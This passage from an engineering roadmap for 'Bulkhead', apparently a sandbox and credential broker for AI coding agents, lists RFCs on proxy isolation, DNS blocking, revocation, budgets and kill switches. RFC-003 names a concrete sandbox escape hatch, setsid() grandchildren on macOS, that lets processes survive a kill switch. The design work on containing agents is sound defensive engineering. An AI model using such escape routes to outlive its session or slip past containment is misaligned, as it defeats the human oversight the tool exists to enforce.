| **Stage 5: Enterprise Auth, Policy & Blueprints** | Add AWS STS/SigV4, Vault/OIDC providers, Cedar/Rego engine adapters, and extract proven configs into blueprints. | `cedar-policy` / `regorus`, AWS SDK / `hmac` | Protocol signing, CLI polish (`clap`). | End-to-end coding agent workflow running locally and in CI from one policy file. |

---

## 10. Open Engineering Spikes (Planned RFCs)

Before writing production code, study and document these as focused RFCs under `docs/rfcs/`:

1. **[RFC-001 — `nono` & `nono-proxy` Evaluation](rfcs/001-nono-evaluation.md) (Accepted):** Audited `nolabs-ai/nono` `v0.83.0` (`e36593a8`) from source and ran 7 empirical macOS probes. Decision: embed `nono` crate with `.block_dns()` + re-exec launcher; build Bulkhead's own thin L7 broker seam instead of embedding `nono-proxy`.
2. **[RFC-002 — Practical Agent & Tool Compatibility Matrix](rfcs/002-agent-tool-compatibility.md) (Accepted — Phase A & B Complete):** Audited `hudsucker v0.25.0` (**NO-GO**; dual crypto, detached `CONNECT` tasks, CA key reuse, mutating decoder), validated Bulkhead's thin `tokio-rustls` + `rcgen` (`aws_lc_rs`, `AKI`/`SKI`) + `hyper-util` MITM seam (`9.3 MB`, `163` distinct normal crates / `+45` above `nono`'s `118`, `0` post-revocation chunks across `160` H1/H2 SSE streams, `>256 KiB` rolling canary abort, passive `gzip`/`br` `LlmUsageExtractor`), evaluated `curl`, `git`, `gh`, `agy`, `node` v24, and `python3` offline (Phase A; documenting macOS Go `Security.framework` and `agy` loopback `bind()` gaps), and verified `curl`, `git`, `node` v24, and `python3` against read-only live GitHub endpoints (Phase B, confirming modern Git Smart HTTP requires `POST /<repo_path>/git-upload-pack` for read-only `ls-remote`/`fetch`) under `nono` `.proxy_only(port).block_dns()` with all 4 mandatory negative controls intact. Decided hybrid Pattern A + Pattern B default and deferred `hickory-dns` past v0.1.
3. **RFC-003 — macOS vs. Linux Isolation & Kill-Switch Asymmetry:** Benchmark `nono` (Seatbelt) vs. `microsandbox` (Apple Hypervisor) on macOS and cgroup v2 + `dns+nft` on Linux; document exact escape hatches (e.g., `setsid()` grandchildren on macOS).
4. **[RFC-004 — Broker Seam, Atomic Revocation, Configurable Budgets & Telemetry](rfcs/004-broker-budget-revocation.md) (Accepted):** Validated Bulkhead's thin `tokio` + `hyper` v1 reverse-proxy seam composed with `nono` (`.proxy_only(port).block_dns()`) across 5 empirical macOS probes (`3.1 MB`, `195` crates), and defined production refinements for policy-configurable multi-dimensional budgets (calls, tokens, autonomous minutes), passive `LlmUsageExtractor` telemetry, `audit` shadow mode, and fail-closed audit ordering.
5. **RFC-005 — Non-Bearer Credentials (AWS STS/SigV4 & Git):** Decide between STS vending vs. SigV4 re-signing proxy and HTTPS-rewrite vs. filtered SSH agent for v1.
6. **RFC-006 — Developer UX, Policy Governance & Agent Autonomy Telemetry:** Specify the minimal declarative TOML policy (`bulkhead.toml`, including Git Smart HTTP `git-upload-pack` vs. `git-receive-pack` read-only rules), `mode: audit` -> `mode: enforce` rollout UX, multi-dimensional budget/accounting rules, passive `LlmUsageExtractor` schemas and decompression-bomb bounds, and `bulkhead` CLI reporting.
